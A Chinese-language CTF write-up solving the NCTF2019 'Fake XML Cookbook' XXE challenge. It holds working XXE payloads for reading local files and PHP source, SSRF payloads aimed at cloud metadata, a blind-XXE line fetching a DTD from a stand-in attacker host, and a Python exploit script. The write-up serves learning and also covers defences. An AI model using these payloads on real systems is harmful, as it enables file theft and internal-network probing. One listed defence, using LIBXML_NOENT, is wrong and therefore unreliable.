# Writeup 4 [NCTF2019] Fake XML Cookbook

该 Writeup 包含XXE的技术原理和这道题完整的解题过程。



## 一、题目信息

- **题目名称**：Fake XML cookbook
- **比赛**：NCTF2019
- **考点**：XXE (XML External Entity Injection)
- **靶机地址**：`http://6ba3cce9-bc05-4453-b68a-f4d2d7f4d392.node5.buuoj.cn:81/`

---

## 二、XXE 技术基础

### 2.1 什么是XXE？

XXE（XML External Entity Injection，XML外部实体注入攻击）是一种利用XML解析器处理外部实体时的安全漏洞。攻击者可以通过注入恶意定义的实体，实现读取任意文件、发起内网请求、执行DOS攻击等。

### 2.2 XML 基础结构

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE 根元素 [
    <!-- 内部实体 -->
    <!ENTITY 实体名 "实体值">
    
    <!-- 外部实体 -->
    <!ENTITY 实体名 SYSTEM "URI/文件路径">
]>
<根元素>
    &实体名;
</根元素>
```

### 2.3 实体类型

|   类型   | 语法                          | 说明                  |
| :------: | ----------------------------- | --------------------- |
| 内部实体 | `<!ENTITY name "value">`      | 实体值直接在DTD中定义 |
| 外部实体 | `<!ENTITY name SYSTEM "URI">` | 从外部URI读取内容     |
| 参数实体 | `<!ENTITY % name "value">`    | 只能在DTD内部使用     |

**DTD** 全称是 **Document Type Definition**（文档类型定义），是 XML 文档中的一个重要组成部分，用于定义 XML 文档的结构、元素、属性和实体。

### 2.4 常见XXE Payload

#### 读取文件

```xml
<!-- Linux 系统文件 -->
<!ENTITY xxe SYSTEM "file:///etc/passwd">

<!-- Windows 系统文件 -->
<!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">

<!-- 使用PHP伪协议读取源码 -->
<!ENTITY xxe SYSTEM "php://filter/read=convert.base64-encode/resource=index.php">
```

#### SSRF（服务端请求伪造）

```xml
<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">
```

#### Blind XXE（带外攻击）

```xml
<!ENTITY % file SYSTEM "php://filter/read=convert.base64-encode/resource=/etc/passwd">
<!ENTITY % dtd SYSTEM "http://attacker.com/evil.dtd">
%dtd;
%send;
```

### 2.5 XXE攻击流程

```
┌─────────────┐    ┌─────────────┐    ┌─────────────────┐
│   攻击者     │───▶│   Web应用   │───▶│  XML解析器       │
│  发送恶意XML │     │  转发请求    │    │  解析外部实体      │
└─────────────┘    └─────────────┘    └─────────┬────────┘
                                                │
                                                ▼
                                         ┌─────────────┐
                                         │  目标文件     │
                                         │  /etc/passwd│
                                         │  或内网服务   │
                                         └─────────────┘
                                                │
┌─────────────┐    ┌─────────────┐    ┌─────────┴────────┐
│   攻击者     │◀───│   Web应用   │◀───│  解析器返回       │
│  获取敏感信息 │     │  返回响应    │    │  文件内容         │
└─────────────┘    └─────────────┘    └──────────────────┘
```

### 2.6 漏洞产生原因

```php
// 危险代码示例
libxml_disable_entity_loader(false);  // 允许加载外部实体
$xml = file_get_contents('php://input');
$data = simplexml_load_string($xml);   // 解析时触发实体加载
```

**关键条件**：

1. 程序接收XML格式的输入
2. 允许加载外部实体（未禁用）
3. 解析结果会返回给用户

---

## 三、题目分析

### 3.1 静态分析

打开首页，看到是一个登录表单：

![XML01](https://raw.gitcode.com/hengdonghui/pic-blog/raw/main/XML01-1776645529307-2.jpg)

查看源码，关键代码在 `<script>` 标签中：

```javascript
function doLogin(){
    var username = $("#username").val();
    var password = $("#password").val();
    
    // 关键点：将用户输入拼接到XML字符串中
    var data = "<user><username>" + username + "</username><password>" + password + "</password></user>"; 
    
    $.ajax({
        type: "POST",
        url: "doLogin.php",
        contentType: "application/xml;charset=utf-8",
        data: data,           // 发送XML格式数据
        dataType: "xml",
        success: function (result) {
            // 处理返回结果
            var code = result.getElementsByTagName("code")[0].childNodes[0].nodeValue;
            var msg = result.getElementsByTagName("msg")[0].childNodes[0].nodeValue;
            // ...
        }
    }); 
}
```

### 3.2 漏洞点确认

1. **数据格式**：前端将用户名和密码拼接成XML字符串
2. **请求方式**：POST 请求发送到 `doLogin.php`
3. **Content-Type**：`application/xml;charset=utf-8`
4. **返回格式**：XML格式的响应

这意味着服务端会解析我们发送的XML，并且没有任何过滤或实体禁用！

### 3.3 攻击思路

由于我们可以完全控制请求体，不需要受限于前端的拼接方式，可以直接发送完整的XML文档，包含DOCTYPE定义和外部实体。

---

## 四、漏洞攻击过程

### 4.1 环境准备

- Burp Suite（用于拦截和修改请求）
- 或者使用Python脚本直接发送请求

### 4.2 抓包分析

使用Burp Suite拦截登录请求，原始请求如下：

```http
POST /doLogin.php HTTP/1.1
Host: b2c97070-57b6-4ce8-961f-c5177031f722.node5.buuoj.cn:81
Content-Type: application/xml;charset=utf-8
Content-Length: 57

<user><username>1</username><password>1</password></user>
```

### 4.3 构造XXE Payload

#### 第一步：测试XXE是否存在

```xml
POST /doLogin.php HTTP/1.1
Host: b2c97070-57b6-4ce8-961f-c5177031f722.node5.buuoj.cn:81
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:149.0) Gecko/20100101 Firefox/149.0
Accept: application/xml, text/xml, */*; q=0.01
Accept-Language: zh-CN,zh;q=0.9,zh-TW;q=0.8,zh-HK;q=0.7,en-US;q=0.6,en;q=0.5
Accept-Encoding: gzip, deflate, br
Content-Type: application/xml;charset=utf-8
X-Requested-With: XMLHttpRequest
Content-Length: 182
Origin: http://b2c97070-57b6-4ce8-961f-c5177031f722.node5.buuoj.cn:81
Connection: keep-alive
Referer: http://b2c97070-57b6-4ce8-961f-c5177031f722.node5.buuoj.cn:81/
Priority: u=0

<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE test [
<!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<user>
    <username>&xxe;</username>
    <password>123</password>
</user>
```

Burp响应报文：

```
HTTP/1.1 200 OK
Server: openresty
Date: Mon, 20 Apr 2026 00:43:13 GMT
Content-Type: text/html; charset=utf-8
Content-Length: 968
Connection: keep-alive
X-Powered-By: PHP/7.4.0RC6
Vary: Accept-Encoding
Cache-Control: no-cache

<result><code>0</code><msg>root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/var/run/ircd:/usr/sbin/nologin
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
_apt:x:100:65534::/nonexistent:/usr/sbin/nologin
</msg></result>
```

证实漏洞存在。

#### 第二步：尝试读取flag

根据CTF常见套路，flag通常位于根目录下：

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE root [
<!ENTITY xxe SYSTEM "file:///flag">
]>
<user>
    <username>&xxe;</username>
    <password>123</password>
</user>
```

#### 第三步：修改请求并发送

在Burp Repeater中修改请求体，并更新Content-Length：

```http
POST /doLogin.php HTTP/1.1
Host: b2c97070-57b6-4ce8-961f-c5177031f722.node5.buuoj.cn:81
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:149.0) Gecko/20100101 Firefox/149.0
Accept: application/xml, text/xml, */*; q=0.01
Accept-Language: zh-CN,zh;q=0.9,zh-TW;q=0.8,zh-HK;q=0.7,en-US;q=0.6,en;q=0.5
Content-Type: application/xml;charset=utf-8
X-Requested-With: XMLHttpRequest
Content-Length: 166
Connection: keep-alive
Referer: http://b2c97070-57b6-4ce8-961f-c5177031f722.node5.buuoj.cn:81/

<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE root [
<!ENTITY xxe SYSTEM "file:///flag">
]>
<user>
    <username>&xxe;</username>
    <password>123</password>
</user>
```

### 4.4 获取Flag

成功响应：

```http
HTTP/1.1 200 OK
Server: openresty
Date: Mon, 20 Apr 2026 00:45:05 GMT
Content-Type: text/html; charset=utf-8
Content-Length: 85
Connection: keep-alive
X-Powered-By: PHP/7.4.0RC6
Vary: Accept-Encoding
Cache-Control: no-cache

<result><code>0</code><msg>flag{dfe08ad9-a12d-4608-a912-cdc8b5548af6}
</msg></result>
```

🎉 **Flag获取成功**：`flag{dfe08ad9-a12d-4608-a912-cdc8b5548af6}`

---

## 五、其他攻击方式

### 5.1 读取PHP源码（Base64编码）

如果直接读取PHP文件会被执行，需要使用php伪协议：

```xml
POST /doLogin.php HTTP/1.1
Host: b2c97070-57b6-4ce8-961f-c5177031f722.node5.buuoj.cn:81
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:149.0) Gecko/20100101 Firefox/149.0
Accept: application/xml, text/xml, */*; q=0.01
Accept-Language: zh-CN,zh;q=0.9,zh-TW;q=0.8,zh-HK;q=0.7,en-US;q=0.6,en;q=0.5
Content-Type: application/xml;charset=utf-8
X-Requested-With: XMLHttpRequest
Content-Length: 226
Connection: keep-alive
Referer: http://b2c97070-57b6-4ce8-961f-c5177031f722.node5.buuoj.cn:81/

<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE root [
<!ENTITY xxe SYSTEM "php://filter/read=convert.base64-encode/resource=doLogin.php">
]>
<user>
    <username>&xxe;</username>
    <password>123</password>
</user>
```

Burp的响应报文：

```
HTTP/1.1 200 OK
Server: openresty
Date: Mon, 20 Apr 2026 00:48:22 GMT
Content-Type: text/html; charset=utf-8
Content-Length: 1154
Connection: keep-alive
Vary: Accept-Encoding
X-Powered-By: PHP/7.4.0RC6
Vary: Accept-Encoding
Cache-Control: no-cache

<result><code>0</code><msg>PD9waHAKLyoqCiogYXV0b3I6IGMwbnkxCiogZGF0ZTogMjAxOC0yLTcKKi8KCiRVU0VSTkFNRSA9ICdhZG1pbic7IC8v6LSm5Y+3CiRQQVNTV09SRCA9ICcwMjRiODc5MzFhMDNmNzM4ZmZmNjY5M2NlMGE3OGM4OCc7IC8v5a+G56CBCiRyZXN1bHQgPSBudWxsOwoKbGlieG1sX2Rpc2FibGVfZW50aXR5X2xvYWRlcihmYWxzZSk7CiR4bWxmaWxlID0gZmlsZV9nZXRfY29udGVudHMoJ3BocDovL2lucHV0Jyk7Cgp0cnl7CgkkZG9tID0gbmV3IERPTURvY3VtZW50KCk7CgkkZG9tLT5sb2FkWE1MKCR4bWxmaWxlLCBMSUJYTUxfTk9FTlQgfCBMSUJYTUxfRFRETE9BRCk7CgkkY3JlZHMgPSBzaW1wbGV4bWxfaW1wb3J0X2RvbSgkZG9tKTsKCgkkdXNlcm5hbWUgPSAkY3JlZHMtPnVzZXJuYW1lOwoJJHBhc3N3b3JkID0gJGNyZWRzLT5wYXNzd29yZDsKCglpZigkdXNlcm5hbWUgPT0gJFVTRVJOQU1FICYmICRwYXNzd29yZCA9PSAkUEFTU1dPUkQpewoJCSRyZXN1bHQgPSBzcHJpbnRmKCI8cmVzdWx0Pjxjb2RlPiVkPC9jb2RlPjxtc2c+JXM8L21zZz48L3Jlc3VsdD4iLDEsJHVzZXJuYW1lKTsKCX1lbHNlewoJCSRyZXN1bHQgPSBzcHJpbnRmKCI8cmVzdWx0Pjxjb2RlPiVkPC9jb2RlPjxtc2c+JXM8L21zZz48L3Jlc3VsdD4iLDAsJHVzZXJuYW1lKTsKCX0JCn1jYXRjaChFeGNlcHRpb24gJGUpewoJJHJlc3VsdCA9IHNwcmludGYoIjxyZXN1bHQ+PGNvZGU+JWQ8L2NvZGU+PG1zZz4lczwvbXNnPjwvcmVzdWx0PiIsMywkZS0+Z2V0TWVzc2FnZSgpKTsKfQoKaGVhZGVyKCdDb250ZW50LVR5cGU6IHRleHQvaHRtbDsgY2hhcnNldD11dGYtOCcpOwplY2hvICRyZXN1bHQ7Cj8+</msg></result>
```

解码后可以看到服务端代码：

```php
<?php
/**
* author: c0ny1
* date: 2018-2-7
*/

$USERNAME = 'admin'; //账号
$PASSWORD = '024b87931a03f738fff6693ce0a78c88'; //密码
$result = null;

libxml_disable_entity_loader(false);
$xmlfile = file_get_contents('php://input');

try{
	$dom = new DOMDocument();
	$dom->loadXML($xmlfile, LIBXML_NOENT | LIBXML_DTDLOAD);
	$creds = simplexml_import_dom($dom);

	$username = $creds->username;
	$password = $creds->password;

	if($username == $USERNAME && $password == $PASSWORD){
		$result = sprintf("<result><code>%d</code><msg>%s</msg></result>",1,$username);
	}else{
		$result = sprintf("<result><code>%d</code><msg>%s</msg></result>"(0,$username);
	}	
}catch(Exception $e){
	$result = sprintf("<result><code>%d</code><msg>%s</msg></result>",3,$e->getMessage());
}

header('Content-Type: text/html; charset=utf-8');
echo $result;
?>

进程已结束，退出代码为 0
```

### 5.2 源码分析

从源码中可以清楚地看到 XXE 漏洞产生的原因：

#### 关键代码行

```php
libxml_disable_entity_loader(false);  // ⚠️ 允许加载外部实体
$dom = new DOMDocument();
$dom->loadXML($xmlfile, LIBXML_NOENT | LIBXML_DTDLOAD);  // ⚠️ 启用了DTD加载
```

#### 参数解释

| 参数                                  | 作用                        |
| ------------------------------------- | --------------------------- |
| `LIBXML_NOENT`                        | 替换XML实体（包括外部实体） |
| `LIBXML_DTDLOAD`                      | 加载DTD（包括外部DTD）      |
| `libxml_disable_entity_loader(false)` | 允许加载外部实体            |

这三个配置组合在一起，**完全开放了XXE攻击的可能性**。

#### 登录凭证（不重要）

源码中还泄露了硬编码的管理员密码：

```php
$USERNAME = 'admin';
$PASSWORD = '024b87931a03f738fff6693ce0a78c88';
```

这个密码看起来是32位的MD5哈希值，不过在这道题里我们不需要登录，直接用XXE就能拿到flag。

---

#### 题目设计的巧妙之处

这道题名为 **"Fake XML cookbook"**（虚假的XML菜谱），暗示了：

1. **Fake**：表面上是一个正常的登录功能，实际是XXE漏洞靶场
2. **XML cookbook**：展示了XML解析的各种"烹饪方式"，包括不安全的配置

题目故意演示了**错误的安全配置**，让学习者理解：

- `libxml_disable_entity_loader(false)` 是错误的
- 应该设置为 `true` 来防御XXE

---

#### 正确配置应该是什么样的？

```php
<?php
// 安全的配置
libxml_disable_entity_loader(true);  // 禁用外部实体

$dom = new DOMDocument();
// 不要使用 LIBXML_NOENT 和 LIBXML_DTDLOAD
$dom->loadXML($xmlfile);

// 或者使用过滤方式
$xmlfile = preg_replace('/<!DOCTYPE[^>]*>/', '', $xmlfile);
```

这样配置后，我们之前发送的payload就无法读取文件了。

### 5.3 尝试其他文件路径

```xml
<!-- 读取hosts文件 -->
<!ENTITY xxe SYSTEM "file:///etc/hosts">

<!-- 读取shadow文件（需要root权限） -->
<!ENTITY xxe SYSTEM "file:///etc/shadow">

<!-- 读取nginx配置 -->
<!ENTITY xxe SYSTEM "file:///etc/nginx/nginx.conf">

<!-- 读取web目录下的其他文件 -->
<!ENTITY xxe SYSTEM "file:///var/www/html/config.php">
```

### 5.4 SSRF探测内网

```xml
<!ENTITY xxe SYSTEM "http://127.0.0.1:80">
<!ENTITY xxe SYSTEM "http://localhost:3306">
<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">  <!-- AWS元数据 -->
```

---

## 六、Python脚本

```python
import requests
import base64

url = "http://b2c97070-57b6-4ce8-961f-c5177031f722.node5.buuoj.cn:81/doLogin.php"

def xxe_read_file(filepath):
    """通过XXE读取文件内容"""
    payload = f'''<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE root [
<!ENTITY xxe SYSTEM "file://{filepath}">
]>
<user>
    <username>&xxe;</username>
    <password>123</password>
</user>'''
    
    headers = {
        "Content-Type": "application/xml;charset=utf-8",
        "X-Requested-With": "XMLHttpRequest"
    }
    
    response = requests.post(url, data=payload.encode('utf-8'), headers=headers)
    
    # 从响应中提取msg内容
    import re
    match = re.search(r'<msg>(.*?)</msg>', response.text, re.DOTALL)
    if match:
        return match.group(1).strip()
    return None

def xxe_read_php_source(filepath):
    """通过XXE读取PHP源码（自动解码base64）"""
    payload = f'''<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE root [
<!ENTITY xxe SYSTEM "php://filter/read=convert.base64-encode/resource={filepath}">
]>
<user>
    <username>&xxe;</username>
    <password>123</password>
</user>'''
    
    headers = {
        "Content-Type": "application/xml;charset=utf-8",
        "X-Requested-With": "XMLHttpRequest"
    }
    
    response = requests.post(url, data=payload.encode('utf-8'), headers=headers)
    
    # 提取base64内容并解码
    import re
    match = re.search(r'<msg>(.*?)</msg>', response.text, re.DOTALL)
    if match:
        try:
            decoded = base64.b64decode(match.group(1).strip()).decode('utf-8')
            return decoded
        except:
            return match.group(1).strip()
    return None

if __name__ == "__main__":
    # 读取flag
    flag = xxe_read_file("/flag")
    print(f"Flag: {flag}")
    
    # 读取源码
    # source = xxe_read_php_source("doLogin.php")
    # print(f"Source code:\n{source}")
```

运行结果：

```
Flag: flag{dfe08ad9-a12d-4608-a912-cdc8b5548af6}

进程已结束，退出代码为 0
```

---

## 七、防御措施

### 7.1 PHP防御方案

```php
<?php
// 方案1：禁用外部实体（推荐）
libxml_disable_entity_loader(true);
$xml = file_get_contents('php://input');
$data = simplexml_load_string($xml);

// 方案2：使用LIBXML_NOENT参数
$data = simplexml_load_string($xml, 'SimpleXMLElement', LIBXML_NOENT);

// 方案3：过滤用户输入
$xml = preg_replace('/<!DOCTYPE[^>]*>/', '', $xml);
?>
```

### 7.2 Java防御方案

```java
// SAXReader
SAXReader reader = new SAXReader();
reader.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true);
reader.setFeature("http://xml.org/sax/features/external-general-entities", false);
reader.setFeature("http://xml.org/sax/features/external-parameter-entities", false);

// DocumentBuilderFactory
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
dbf.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true);
dbf.setFeature("http://xml.org/sax/features/external-general-entities", false);
```

### 7.3 Python防御方案

```python
from lxml import etree

# 安全解析
parser = etree.XMLParser(resolve_entities=False)
tree = etree.fromstring(xml_string, parser)

# 或使用defusedxml库
from defusedxml import lxml as defused_lxml
tree = defused_lxml.fromstring(xml_string)
```

### 7.4 通用建议

1. **禁用外部实体**：在所有XML解析器中禁用外部实体
2. **使用安全库**：使用`defusedxml`等安全库
3. **输入验证**：过滤或拒绝包含`<!DOCTYPE`的输入
4. **最小权限**：Web应用使用低权限用户运行
5. **使用JSON**：如无特殊需求，使用JSON替代XML

---

## 八、总结

### 8.1 题目收获

通过这道题，我学到了：

1. **漏洞识别**：从前端代码中识别XML拼接，判断可能存在XXE
2. **Payload构造**：掌握XML实体定义的语法
3. **攻击技巧**：通过file://协议读取服务器文件
4. **工具使用**：Burp Suite抓包改包的基本操作

### 8.2 XXE的危害

| 危害类型 | 说明                                       | 严重程度 |
| -------- | ------------------------------------------ | -------- |
| 文件读取 | 读取敏感文件如/etc/passwd、配置文件        | 🔴 高危   |
| SSRF     | 探测内网、攻击内部服务                     | 🔴 高危   |
| DOS攻击  | 递归实体导致内存耗尽（Billion Laughs攻击） | 🟡 中危   |
| RCE      | PHP环境下通过expect协议执行命令（需扩展）  | 🔴 高危   |

### 8.3 检测思路

- 黑盒：提交包含外部实体的XML，观察响应变化
- 白盒：搜索`simplexml_load_string`、`DOMDocument`、`XMLReader`等函数
- 代码审计：检查是否禁用外部实体加载

---

## 九、参考资料

1. [OWASP XXE Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/XML_External_Entity_Prevention_Cheat_Sheet.html)
2. [PortSwigger - XXE Injection](https://portswigger.net/web-security/xxe)
3. [XXE - CTF Wiki](https://ctf-wiki.org/web/xxe/)

---

**Writeup作者**：Rambo
**完成日期**：2026年4月20日
**靶机平台**：BUUCTF  

希望这份Writeup对你有帮助！如果有任何问题或建议，欢迎交流讨论。
